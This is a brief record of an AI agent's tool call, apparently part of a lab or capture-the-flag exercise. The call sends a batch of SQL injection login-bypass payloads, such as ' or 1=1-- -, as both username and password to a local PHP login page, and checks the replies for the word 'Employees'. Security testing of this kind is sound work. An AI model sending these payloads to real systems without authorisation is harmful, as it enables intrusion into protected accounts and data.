# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"password":"{{params(payload)}}","username":"{{params(payload)}}"},"fuzztag":true,"keyword":"Employees","max-requests":49,"method":"POST","url":"http://127.0.0.1:32879/index.php","variables":{"payload":["admin' or '1'='1","admin'-- -","' or 1=1-- -","admin\" or \"1\"=\"1","' or '1'='1' limit 1-- -","homer","admin"]}},"identifier":"sqli_login_batch_fixed"}
```

